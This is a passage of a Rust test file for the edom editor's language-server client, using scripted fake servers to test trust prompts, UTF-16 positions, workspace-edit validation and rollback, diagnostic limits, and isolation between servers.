    wait_until(&mut ed, "the server", 10, |ed| ed.view().lsp_ready(ts));
    assert_eq!(processes.spawned()[0].program, "my-tsls");
}

/// A file whose server is not installed, in a directory not trusted, asks nothing: no
/// server would start (LSP-0012). With the server there, the trust question is asked.
// spec: packages/lsp#R3, platform/processes#R10
#[test]
fn no_trust_question_for_a_server_that_is_not_installed() {
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/elsewhere/package.json", "{}\n");
    fs.add_file("/elsewhere/Cargo.toml", "[package]\n");
    fs.add_file("/elsewhere/src/main.rs", "fn main() {}\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let for_server = log.clone();
    processes.piped_program("rust-analyzer", move |_| {
        fake_server(for_server.clone(), false)
    });
    ed.set_process_runner(processes.clone());
    ed.api().set_lsp(true);
    // JSON's default server (vscode-json-language-server) is not installed here.
    ed.open_file("/elsewhere/package.json").unwrap();
    ed.poll_background();
    assert!(
        !ed.trust_question_pending() && ed.minibuffer().is_none(),
        "nothing asked for an absent server"
    );
    // rust-analyzer is: its project's trust is asked for.
    ed.open_file("/elsewhere/src/main.rs").unwrap();
    ed.poll_background();
    assert!(
        ed.trust_question_pending() || ed.minibuffer().is_some(),
        "asked for a server that would start"
    );
}

/// Positions to and from the server are UTF-16 units (decision 0153): with astral
/// characters before them, the server's diagnostic lands on the characters it names, and
/// an edit after them is sent at the column the server counts.
// spec: core/text#R12, core/text#R13, core/text#R23, packages/lsp#R14
#[test]
fn positions_with_astral_characters_are_counted_in_utf16_units() {
    // a 😀 b 🦀 c d: characters 0..6, UTF-16 units 0, 1-2, 3, 4-5, 6, 7.
    let Fixture { mut ed, log, .. } = fixture_with(false, "a😀b🦀cd\nx\n");
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the diagnostic", 10, |ed| {
        !ed.view().diagnostics(buffer).is_empty()
    });
    // The server's (0, 3)..(0, 7) is "b🦀c", characters 2..5.
    let d = &ed.api().diagnostics(buffer)[0];
    assert_eq!((d.start, d.end), (2, 5));
    // Typed at the end of the first line, the change is at UTF-16 column 8.
    ed.set_point(buffer, 6).unwrap();
    type_str(&mut ed, "!");
    wait_log(&log, |m| m.iter().any(|m| m == "textDocument/didChange"));
    let change = log
        .lock()
        .unwrap()
        .iter()
        .rfind(|m| m["method"].as_str() == Some("textDocument/didChange"))
        .cloned()
        .unwrap();
    let change = &change["params"]["contentChanges"][0];
    assert_eq!(change["text"].as_str(), Some("!"), "{change}");
    assert_eq!(change["range"]["start"], pos(0, 8), "{change}");
    assert_eq!(change["range"]["end"], pos(0, 8), "{change}");
}

/// A request from the server.
fn server_request(id: i64, method: &str, params: Json) -> Json {
    object([
        ("jsonrpc", Json::from("2.0")),
        ("id", Json::from(id)),
        ("method", Json::from(method)),
        ("params", params),
    ])
}

/// A fake server that logs every message it is sent, answers requests as `answer` does,
/// and sends `requests` when the first document is opened. The client's answers to them
/// are logged, not answered.
fn requesting_server(log: Arc<Mutex<Vec<Json>>>, requests: Vec<Json>) -> FakePiped {
    let mut pending: Vec<u8> = Vec::new();
    let mut sent = false;
    FakePiped::new(move |input| {
        pending.extend_from_slice(input);
        let mut out = Vec::new();
        loop {
            let text = String::from_utf8_lossy(&pending).into_owned();
            let Some(header_end) = text.find("\r\n\r\n") else {
                break;
            };
            let length: usize = text[..header_end]
                .trim()
                .strip_prefix("Content-Length: ")
                .unwrap()
                .parse()
                .unwrap();
            let start = header_end + 4;
            if pending.len() < start + length {
                break;
            }
            let body = String::from_utf8(pending[start..start + length].to_vec()).unwrap();
            pending.drain(..start + length);
            let message = serde_json::from_str::<Json>(&body).unwrap();
            log.lock().unwrap().push(message.clone());
            let method = message["method"].as_str().unwrap_or("").to_owned();
            if method == "textDocument/didOpen" && !sent {
                sent = true;
                for request in &requests {
                    out.extend(frame(request));
                }
            }
            if message["id"].is_null() || method.is_empty() {
                continue;
            }
            if let Some(result) = answer(&method, &message["params"]) {
                out.extend(frame(&object([
                    ("jsonrpc", Json::from("2.0")),
                    ("id", message["id"].clone()),
                    ("result", result),
                ])));
            }
        }
        FakePipeReply {
            stdout: out,
            ..FakePipeReply::default()
        }
    })
}

/// An editor whose rust-analyzer is [`requesting_server`] sending `requests`, with
/// `/proj/src/main.rs` and `/proj/src/lib.rs`.
fn requesting_fixture(requests: Vec<Json>) -> (Editor, Arc<Mutex<Vec<Json>>>) {
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/Cargo.toml", "[package]\n");
    fs.add_file("/proj/src/main.rs", "fn main() {}\n");
    fs.add_file("/proj/src/lib.rs", "pub fn f() {}\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let for_server = log.clone();
    processes.piped_program("rust-analyzer", move |_| {
        requesting_server(for_server.clone(), requests.clone())
    });
    ed.set_process_runner(processes);
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    (ed, log)
}

/// The client's answer to the server's request `id`, once it has come.
fn answer_to(ed: &mut Editor, log: &Mutex<Vec<Json>>, id: i64) -> Json {
    let started = Instant::now();
    loop {
        ed.poll_background();
        let found = log
            .lock()
            .unwrap()
            .iter()
            .find(|m| m["id"] == id && m["method"].is_null())
            .cloned();
        if let Some(found) = found {
            return found;
        }
        assert!(
            started.elapsed() < Duration::from_secs(10),
            "no answer to {id}"
        );
        std::thread::sleep(Duration::from_millis(2));
    }
}

fn text_edit(line: i64, text: &str) -> Json {
    object([
        ("range", range((line, 0), (line, 0))),
        ("newText", Json::from(text)),
    ])
}

fn document_edit(uri: &str, edits: Vec<Json>) -> Json {
    object([
        (
            "textDocument",
            object([("uri", Json::from(uri)), ("version", Json::Null)]),
        ),
        ("edits", Json::Array(edits)),
    ])
}

// spec: packages/lsp#R13, packages/lsp#R30, packages/lsp#R31
#[test]
fn the_server_is_told_its_folder_and_file_operations_are_refused_with_a_reason() {
    let (mut ed, log) = requesting_fixture(vec![
        server_request(901, "workspace/workspaceFolders", Json::Null),
        server_request(
            902,
            "workspace/applyEdit",
            object([(
                "edit",
                object([(
                    "documentChanges",
                    Json::Array(vec![
                        document_edit(URI, vec![text_edit(0, "// a\n")]),
                        object([
                            ("kind", Json::from("create")),
                            ("uri", Json::from("file:///proj/src/new.rs")),
                        ]),
                    ]),
                )]),
            )]),
        ),
        server_request(903, "window/unknownThing", Json::Null),
    ]);
    let main = ed.open_file("/proj/src/main.rs").unwrap();
    let folders = answer_to(&mut ed, &log, 901);
    assert_eq!(
        folders["result"],
        Json::Array(vec![object([
            ("uri", Json::from("file:///proj")),
            ("name", Json::from("proj")),
        ])])
    );
    let applied = answer_to(&mut ed, &log, 902);
    assert_eq!(applied["result"]["applied"], Json::Bool(false), "{applied}");
    assert_eq!(
        applied["result"]["failureReason"].as_str(),
        Some("The language server wanted to create a file, which edom does not do")
    );
    assert_eq!(
        ed.buffer(main).unwrap().text(),
        "fn main() {}\n",
        "nothing applied"
    );
    let unknown = answer_to(&mut ed, &log, 903);
    assert_eq!(unknown["error"]["code"], Json::from(-32601));
    assert_eq!(
        unknown["error"]["message"].as_str(),
        Some("edom does not do window/unknownThing")
    );
}

// spec: packages/lsp#R25, packages/lsp#R32
#[test]
fn a_workspace_edit_that_fails_in_one_file_changes_none() {
    let (mut ed, log) = requesting_fixture(vec![server_request(
        904,
        "workspace/applyEdit",
        object([(
            "edit",
            object([(
                "documentChanges",
                Json::Array(vec![
                    document_edit(URI, vec![text_edit(0, "// a\n")]),
                    document_edit("file:///proj/src/lib.rs", vec![text_edit(0, "// b\n")]),
                ]),
            )]),
        )]),
    )]);
    // lib.rs is open, and refuses edits.
    let lib = ed.visit_file("/proj/src/lib.rs").unwrap();
    ed.set_buffer_read_only(lib, true).unwrap();
    let main = ed.open_file("/proj/src/main.rs").unwrap();
    let applied = answer_to(&mut ed, &log, 904);
    assert_eq!(applied["result"]["applied"], Json::Bool(false), "{applied}");
    assert!(applied["result"]["failureReason"].is_string(), "{applied}");
    assert_eq!(
        ed.buffer(main).unwrap().text(),
        "fn main() {}\n",
        "taken back"
    );
    assert!(!ed.buffer(main).unwrap().is_modified());
    assert_eq!(ed.buffer(lib).unwrap().text(), "pub fn f() {}\n");
}

/// The messages framed in `pending`, taken from it; what is not whole yet stays.
fn take_messages(pending: &mut Vec<u8>) -> Vec<Json> {
    let mut messages = Vec::new();
    loop {
        let text = String::from_utf8_lossy(pending).into_owned();
        let Some(header_end) = text.find("\r\n\r\n") else {
            break;
        };
        let length: usize = text[..header_end]
            .trim()
            .strip_prefix("Content-Length: ")
            .unwrap()
            .parse()
            .unwrap();
        let start = header_end + 4;
        if pending.len() < start + length {
            break;
        }
        let body = String::from_utf8(pending[start..start + length].to_vec()).unwrap();
        pending.drain(..start + length);
        messages.push(serde_json::from_str::<Json>(&body).unwrap());
    }
    messages
}

fn response(id: Json, result: Json) -> Json {
    object([
        ("jsonrpc", Json::from("2.0")),
        ("id", id),
        ("result", result),
    ])
}

fn error_response(id: Json, message: &str) -> Json {
    object([
        ("jsonrpc", Json::from("2.0")),
        ("id", id),
        (
            "error",
            object([
                ("code", Json::from(-32603)),
                ("message", Json::from(message)),
            ]),
        ),
    ])
}

/// What a scripted server sends for a message it was sent: `Some` replaces what it would
/// do (answer requests as [`answer`] does), `None` keeps it.
type Script = fn(&Json) -> Option<Vec<Json>>;

/// A fake server that logs every message it is sent and does what `script` says.
fn scripted_server(log: Arc<Mutex<Vec<Json>>>, script: Script) -> FakePiped {
    let mut pending: Vec<u8> = Vec::new();
    FakePiped::new(move |input| {
        pending.extend_from_slice(input);
        let mut out = Vec::new();
        for message in take_messages(&mut pending) {
            log.lock().unwrap().push(message.clone());
            if let Some(replies) = script(&message) {
                for reply in replies {
                    out.extend(frame(&reply));
                }
                continue;
            }
            let method = message["method"].as_str().unwrap_or("");
            if message["id"].is_null() || method.is_empty() {
                continue;
            }
            if let Some(result) = answer(method, &message["params"]) {
                out.extend(frame(&response(message["id"].clone(), result)));
            }
        }
        FakePipeReply {
            stdout: out,
            ..FakePipeReply::default()
        }
    })
}

/// An editor whose rust-analyzer is [`scripted_server`] with `script`, `/proj` trusted.
fn scripted_fixture(script: Script) -> (Editor, Arc<Mutex<Vec<Json>>>) {
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/Cargo.toml", "[package]\n");
    fs.add_file("/proj/src/main.rs", "fn main() {}\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let for_server = log.clone();
    processes.piped_program("rust-analyzer", move |_| {
        scripted_server(for_server.clone(), script)
    });
    ed.set_process_runner(processes);
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    (ed, log)
}

fn status(ed: &Editor, buffer: edom_core::BufferId) -> Option<edom_lsp::LspStatus> {
    ed.view()
        .lsp_server_status(buffer)
        .map(|(_, status)| status)
}

fn diagnostic(severity: i64, message: &str) -> Json {
    object([
        ("range", range((0, 3), (0, 7))),
        ("severity", Json::from(severity)),
        ("message", Json::from(message)),
    ])
}

fn published(uri: &str, diagnostics: Vec<Json>) -> Json {
    notification(
        "textDocument/publishDiagnostics",
        object([
            ("uri", Json::from(uri)),
            ("diagnostics", Json::Array(diagnostics)),
        ]),
    )
}

/// Turned off, the client leaves no diagnostics and no counts on the mode line; restarted,
/// a server's buffers lose theirs until the new server publishes.
// spec: packages/lsp#R1, packages/lsp#R36
#[test]
fn turning_the_client_off_or_restarting_clears_the_counts() {
    let Fixture {
        mut ed, processes, ..
    } = fixture(false);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the diagnostic", 10, |ed| {
        ed.view().lsp_counts(buffer) == (1, 0)
    });
    ed.api().lsp_restart().unwrap();
    assert_eq!(ed.view().lsp_counts(buffer), (0, 0));
    assert!(ed.view().diagnostics(buffer).is_empty());
    assert_eq!(processes.spawned().len(), 2, "started again");
    wait_until(&mut ed, "the new server's diagnostic", 10, |ed| {
        ed.view().lsp_counts(buffer) == (1, 0)
    });
    ed.api().set_lsp(false);
    assert_eq!(ed.view().lsp_counts(buffer), (0, 0));
    assert!(ed.view().diagnostics(buffer).is_empty());
    assert!(!ed.view().lsp_attached(buffer));
    assert!(ed
        .mode_line_segments(buffer)
        .into_iter()
        .all(|s| !s.name.starts_with("lsp")));
}

/// A server that refuses `initialize`, or does not answer it in time, is killed and shown
/// stopped: what was queued for it is dropped, and its buffer's requests fail at once.
// spec: packages/lsp#R33, packages/lsp#R34, packages/lsp#R35
#[test]
fn a_server_that_fails_to_initialize_is_stopped() {
    fn refuse(message: &Json) -> Option<Vec<Json>> {
        (message["method"] == "initialize")
            .then(|| vec![error_response(message["id"].clone(), "bad init")])
    }
    let (mut ed, log) = scripted_fixture(refuse);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the refusal", 10, |ed| {
        status(ed, buffer) == Some(edom_lsp::LspStatus::Stopped)
    });
    let message = ed.message().unwrap_or_default().to_owned();
    assert!(
        message.ends_with("language server stopped: bad init"),
        "{message}"
    );
    assert_eq!(methods(&log), ["initialize"], "the queued didOpen dropped");
    let refused = ed.api().lsp_hover().unwrap_err();
    assert_eq!(refused.message, "The language server is not running");
    assert_eq!(ed.view().lsp_pending(), 0);
    let shown: Vec<String> = ed
        .mode_line_segments(buffer)
        .into_iter()
        .filter(|s| s.name == "lsp")
        .map(|s| s.text.text)
        .collect();
    assert_eq!(shown, ["rust-analyzer!"]);

    fn mute(message: &Json) -> Option<Vec<Json>> {
        (message["method"] == "initialize").then(Vec::new)
    }
    let (mut ed, log) = scripted_fixture(mute);
    ed.api()
        .set_lsp_initialize_timeout(Duration::from_millis(50));
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the timeout", 10, |ed| {
        status(ed, buffer) == Some(edom_lsp::LspStatus::Stopped)
    });
    let message = ed.message().unwrap_or_default().to_owned();
    assert!(
        message.ends_with("language server stopped: it did not answer initialize in time"),
        "{message}"
    );
    assert_eq!(methods(&log), ["initialize"]);
    assert_eq!(ed.view().lsp_pending(), 0);
}

const GO_URI: &str = "file:///proj/cmd/main.go";

/// Two servers: one cannot answer the other's request, nor publish diagnostics into the
/// other's documents.
// spec: packages/lsp#R41, packages/lsp#R43, packages/model#R66
#[test]
fn one_server_cannot_answer_or_diagnose_for_another() {
    fn rust(message: &Json) -> Option<Vec<Json>> {
        match message["method"].as_str() {
            Some("textDocument/didOpen") => {
                Some(vec![published(URI, vec![diagnostic(1, "unused function")])])
            }
            // Its hover waits.
            Some("textDocument/hover") => Some(Vec::new()),
            _ => None,
        }
    }
    fn go(message: &Json) -> Option<Vec<Json>> {
        if message["method"] != "textDocument/didOpen" {
            return None;
        }
        // Answers to every id it might guess, and diagnostics for the Rust file.
        let mut out: Vec<Json> = (1..=50)
            .map(|id| {
                response(
                    Json::from(id),
                    object([("contents", Json::from("hijacked"))]),
                )
            })
            .collect();
        out.push(published(URI, vec![diagnostic(1, "hijacked")]));
        out.push(published(GO_URI, vec![diagnostic(2, "mine")]));
        Some(out)
    }
    let mut ed = lsp_editor();
    let fs = Arc::new(MemFs::new());
    fs.add_file("/proj/Cargo.toml", "[package]\n");
    fs.add_file("/proj/src/main.rs", "fn main() {\n    main();\n}\n");
    fs.add_file("/proj/go.mod", "module x\n");
    fs.add_file("/proj/cmd/main.go", "package main\n");
    ed.set_file_system(fs);
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let (for_rust, for_go) = (log.clone(), log.clone());
    processes.piped_program("rust-analyzer", move |_| {
        scripted_server(for_rust.clone(), rust)
    });
    processes.piped_program("gopls", move |_| scripted_server(for_go.clone(), go));
    ed.set_process_runner(processes);
    ed.api().set_lsp(true);
    ed.trust_directory(Path::new("/proj"), false).unwrap();

    let rs = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the Rust diagnostic", 10, |ed| {
        !ed.view().diagnostics(rs).is_empty()
    });
    ed.api().lsp_hover().unwrap();
    assert_eq!(ed.view().lsp_pending(), 1);
    let go_buffer = ed.open_file("/proj/cmd/main.go").unwrap();
    wait_until(&mut ed, "the Go diagnostic", 10, |ed| {
        !ed.view().diagnostics(go_buffer).is_empty()
    });
    assert_eq!(ed.view().diagnostics(go_buffer)[0].message, "mine");
    let rust_messages: Vec<String> = ed
        .view()
        .diagnostics(rs)
        .into_iter()
        .map(|d| d.message)
        .collect();
    assert_eq!(rust_messages, ["unused function"]);
    assert_eq!(ed.view().lsp_counts(rs), (1, 0));
    assert_eq!(
        ed.view().lsp_pending(),
        1,
        "the hover waits for its own server"
    );
    assert_ne!(ed.message(), Some("hijacked"));
}

/// Of a file's diagnostics, the first 10 000 are kept, each message cut to 4096
/// characters, and the mode line counts those kept.
// spec: packages/lsp#R43
#[test]
fn diagnostics_are_bounded_in_number_and_length() {
    fn flood(message: &Json) -> Option<Vec<Json>> {
        if message["method"] != "textDocument/didOpen" {
            return None;
        }
        let mut all = vec![diagnostic(1, &"x".repeat(5000))];
        all.extend((1..10_000).map(|_| diagnostic(1, "e")));
        all.push(diagnostic(2, "past the bound"));
        Some(vec![published(URI, all)])
    }
    let (mut ed, _) = scripted_fixture(flood);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the diagnostics", 30, |ed| {
        ed.view().lsp_counts(buffer) != (0, 0)
    });
    assert_eq!(ed.view().lsp_counts(buffer), (10_000, 0));
    let kept = ed.view().diagnostics(buffer);
    assert_eq!(kept.len(), 10_000);
    assert_eq!(
        kept.iter().map(|d| d.message.chars().count()).max(),
        Some(4096)
    );
}

/// When the owner stops trusting a directory, its servers stop and its buffers are not
/// served (nor is he asked) until it is trusted again.
// spec: packages/lsp#R38
#[test]
fn a_directory_no_longer_trusted_stops_its_servers() {
    let Fixture {
        mut ed, processes, ..
    } = fixture(false);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the diagnostic", 10, |ed| {
        ed.view().lsp_counts(buffer) == (1, 0)
    });
    assert!(ed.untrust_directory(Path::new("/proj")).unwrap());
    assert!(!ed.view().lsp_attached(buffer));
    assert!(ed.view().diagnostics(buffer).is_empty());
    assert_eq!(ed.view().lsp_counts(buffer), (0, 0));
    keys(&mut ed, "C-g");
    ed.poll_background();
    assert_eq!(processes.spawned().len(), 1, "not started again");
    assert!(!ed.trust_question_pending(), "nor asked");
    assert!(!ed.view().lsp_attached(buffer));
    ed.trust_directory(Path::new("/proj"), false).unwrap();
    wait_until(&mut ed, "a new server", 10, |ed| {
        ed.view().lsp_ready(buffer)
    });
    assert_eq!(processes.spawned().len(), 2);
}

/// A rename computed for text the buffer no longer has is not applied.
// spec: packages/lsp#R48
#[test]
fn a_rename_for_text_since_changed_is_not_applied() {
    let Fixture { mut ed, .. } = fixture(false);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the server", 10, |ed| ed.view().lsp_ready(buffer));
    ed.set_point(buffer, 16).unwrap();
    ed.api().lsp_rename("start").unwrap();
    // Typed before the answer is taken.
    ed.set_point(buffer, 0).unwrap();
    type_str(&mut ed, " ");
    wait_until(&mut ed, "the refusal", 10, |ed| {
        ed.message() == Some("The buffer changed while the language server worked")
    });
    assert!(!ed.text().contains("start"), "{}", ed.text());
    assert!(ed.text().starts_with(" fn main"));
}

fn versioned_edit(uri: &str, version: i64, edits: Vec<Json>) -> Json {
    object([
        (
            "textDocument",
            object([("uri", Json::from(uri)), ("version", Json::from(version))]),
        ),
        ("edits", Json::Array(edits)),
    ])
}

fn apply_edit(id: i64, edit: Json) -> Json {
    server_request(id, "workspace/applyEdit", object([("edit", edit)]))
}

/// A workspace edit is checked whole before anything changes: `documentChanges` wins over
/// `changes`, versions are the buffers', edits may not overlap, and the size is bounded.
// spec: packages/lsp#R49, packages/lsp#R50, packages/lsp#R51, packages/lsp#R53
#[test]
fn workspace_edits_are_checked_whole_before_anything_changes() {
    let mut many = serde_json::Map::new();
    for i in 0..1001 {
        many.insert(
            format!("file:///proj/src/f{i}.rs"),
            Json::Array(vec![text_edit(0, "x")]),
        );
    }
    let overlapping = Json::Array(vec![
        object([
            ("range", range((0, 0), (0, 5))),
            ("newText", Json::from("a")),
        ]),
        object([
            ("range", range((0, 3), (0, 8))),
            ("newText", Json::from("b")),
        ]),
    ]);
    let (mut ed, log) = requesting_fixture(vec![
        apply_edit(
            905,
            object([(
                "documentChanges",
                Json::Array(vec![versioned_edit(
                    URI,
                    99,
                    vec![text_edit(0, "// old\n")],
                )]),
            )]),
        ),
        apply_edit(
            906,
            object([
                (
                    "changes",
                    object([(URI, Json::Array(vec![text_edit(0, "// c\n")]))]),
                ),
                (
                    "documentChanges",
                    Json::Array(vec![versioned_edit(URI, 1, vec![text_edit(0, "// d\n")])]),
                ),
            ]),
        ),
        apply_edit(907, object([("changes", Json::Object(many))])),
        apply_edit(908, object([("changes", object([(URI, overlapping)]))])),
    ]);
    let main = ed.open_file("/proj/src/main.rs").unwrap();
    let reason = |answer: &Json| {
        answer["result"]["failureReason"]
            .as_str()
            .map(str::to_owned)
    };

    let old = answer_to(&mut ed, &log, 905);
    assert_eq!(old["result"]["applied"], Json::Bool(false), "{old}");
    assert!(
        reason(&old)
            .is_some_and(|r| r.starts_with("The language server's edit is for another version of")),
        "{old}"
    );
    let both = answer_to(&mut ed, &log, 906);
    assert_eq!(both["result"]["applied"], Json::Bool(true), "{both}");
    assert_eq!(
        ed.buffer(main).unwrap().text(),
        "// d\nfn main() {}\n",
        "documentChanges only"
    );
    let large = answer_to(&mut ed, &log, 907);
    assert_eq!(
        reason(&large).as_deref(),
        Some("The language server proposed too large a change")
    );
    let overlap = answer_to(&mut ed, &log, 908);
    assert!(
        reason(&overlap).is_some_and(|r| r.starts_with("The language server's edits overlap in")),
        "{overlap}"
    );
    assert_eq!(ed.buffer(main).unwrap().text(), "// d\nfn main() {}\n");
}

/// A file reached through a link inside the server's root to a directory outside it, even
/// a trusted one, is outside the root.
// spec: packages/lsp#R52
#[test]
fn a_link_out_of_the_root_is_outside_it() {
    let base = std::env::temp_dir().join(format!("edom-lsp-link-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    let (proj, other) = (base.join("proj"), base.join("other"));
    std::fs::create_dir_all(proj.join("src")).unwrap();
    std::fs::create_dir_all(&other).unwrap();
    std::fs::write(proj.join("Cargo.toml"), "[package]\n").unwrap();
    std::fs::write(proj.join("src/main.rs"), "fn main() {}\n").unwrap();
    std::fs::write(other.join("x.rs"), "fn x() {}\n").unwrap();
    std::os::unix::fs::symlink(&other, proj.join("src/out")).unwrap();
    let through = proj.join("src/out/x.rs");
    let uri = format!("file://{}", through.display());

    let mut ed = lsp_editor();
    ed.set_file_system(Arc::new(RealFs));
    let processes = Arc::new(MemProcesses::new());
    let log: Arc<Mutex<Vec<Json>>> = Arc::default();
    let for_server = log.clone();
    let requests = vec![apply_edit(
        909,
        object([(
            "changes",
            object([(uri.as_str(), Json::Array(vec![text_edit(0, "// in\n")]))]),
        )]),
    )];
    processes.piped_program("rust-analyzer", move |_| {
        requesting_server(for_server.clone(), requests.clone())
    });
    ed.set_process_runner(processes);
    ed.api().set_lsp(true);
    ed.trust_directory(&proj, false).unwrap();
    ed.trust_directory(&other, false).unwrap();
    // Open, as an edit the owner did not ask for needs.
    let linked = ed.visit_file(&through).unwrap();
    ed.open_file(proj.join("src/main.rs")).unwrap();
    let refused = answer_to(&mut ed, &log, 909);
    let _ = std::fs::remove_dir_all(&base);
    assert_eq!(refused["result"]["applied"], Json::Bool(false), "{refused}");
    assert!(
        refused["result"]["failureReason"]
            .as_str()
            .is_some_and(|r| r.ends_with("outside its project")),
        "{refused}"
    );
    assert_eq!(ed.buffer(linked).unwrap().text(), "fn x() {}\n");
}

/// A definition answered after point moved does not jump: the owner's next keys stay in
/// the buffer they were typed for.
// spec: packages/lsp#R60
#[test]
fn a_definition_answered_after_point_moved_is_dropped() {
    let Fixture { mut ed, log, .. } = fixture(false);
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the diagnostic", 10, |ed| {
        !ed.view().diagnostics(buffer).is_empty()
    });
    ed.api().lsp_find_definition().unwrap();
    // Before the answer is taken: point moves.
    type_str(&mut ed, "x");
    let moved = ed.buffer(buffer).unwrap().point();
    wait_log(&log, |m| m.iter().any(|m| m == "textDocument/definition"));
    wait_until(&mut ed, "the late answer", 10, |ed| {
        ed.message() == Some("The language server answered after point moved")
    });
    assert_eq!(ed.current_buffer(), buffer);
    assert_eq!(ed.buffer(buffer).unwrap().point(), moved);
}

// spec: packages/lsp#R64
#[test]
fn a_buffer_a_package_ensured_is_served_with_the_mode_off() {
    let Fixture {
        mut ed,
        processes,
        log,
    } = fixture(false);
    ed.api().set_lsp(false);
    let other = ed.open_file("/proj/src/main.rs").unwrap();
    ed.poll_background();
    assert!(processes.spawned().is_empty(), "the mode is off");
    assert!(!ed.api().lsp_attached(other));
    ed.api().lsp_ensure(other);
    wait_until(&mut ed, "the server", 10, |ed| ed.view().lsp_ready(other));
    // Its changes are sent, and its requests answered.
    type_str(&mut ed, "// ");
    wait_log(&log, |m| m.iter().any(|x| x == "textDocument/didChange"));
    ed.api().lsp_hover().unwrap();
    wait_log(&log, |m| m.iter().any(|x| x == "textDocument/hover"));
    // Another buffer of the language is not served.
    let second = ed.open_file("/proj/src/new.rs").unwrap();
    ed.switch_to_buffer(second).unwrap();
    keys(&mut ed, "C-g");
    assert!(!ed.api().lsp_attached(second));
    assert_eq!(
        methods(&log)
            .iter()
            .filter(|m| *m == "textDocument/didOpen")
            .count(),
        1
    );
}

/// Call the registry's function `name` with `args` through `Ed::call`, as another package
/// would, and return what it answered.
fn call(ed: &mut Editor, name: &str, args: Vec<Value>) -> Result<Value, String> {
    let answer = Arc::new(Mutex::new(None));
    let keep = answer.clone();
    ed.api().call(name, args, move |_, value| {
        *keep.lock().unwrap() = Some(value.map_err(|e| e.message));
    });
    let value = answer.lock().unwrap().take();
    value.expect("a native function answers at once")
}

// spec: packages/lsp#R65, packages/lsp#R66, packages/lsp#R67
#[test]
fn eglot_and_lsp_mode_functions_name_the_buffers_server() {
    let Fixture { mut ed, .. } = fixture(false);
    // A buffer no server serves.
    for name in ["eglot-current-server", "lsp-workspace-root"] {
        assert_eq!(call(&mut ed, name, vec![]), Ok(Value::nil()), "{name}");
    }
    assert_eq!(
        call(&mut ed, "eglot-managed-p", vec![]),
        Ok(Value::Bool(false))
    );
    let buffer = ed.open_file("/proj/src/main.rs").unwrap();
    wait_until(&mut ed, "the server", 10, |ed| ed.view().lsp_ready(buffer));
    assert_eq!(
        call(&mut ed, "eglot-managed-p", vec![]),
        Ok(Value::Bool(true))
    );
    assert_eq!(
        call(&mut ed, "eglot-current-server", vec![]),
        Ok(Value::List(vec![
            Value::Str("rust-analyzer".into()),
            Value::Str("/proj".into())
        ]))
    );
    assert_eq!(
        call(&mut ed, "lsp-workspace-root", vec![]),
        Ok(Value::Str("/proj".into()))
    );
    // lsp-mode's PATH is not taken: refused, not ignored.
    assert!(call(
        &mut ed,
        "lsp-workspace-root",
        vec![Value::Str("/proj".into())]
    )
    .is_err());
}

/// eglot's name of the server programs is an alias of the package's own setting.
// spec: packages/lsp#R68
#[test]
fn eglot_server_programs_is_the_packages_server_programs() {
    let ed = lsp_editor();
    assert_eq!(
        ed.package_setting("", "eglot-server-programs"),
        ed.package_setting("edom-lsp", "server-programs")
    );
    assert!(ed.package_setting("", "eglot-server-programs").is_some());
    assert_eq!(ed.feature_provider("eglot").as_deref(), Some("edom-lsp"));
    assert_eq!(ed.feature_provider("lsp-mode").as_deref(), Some("edom-lsp"));
}
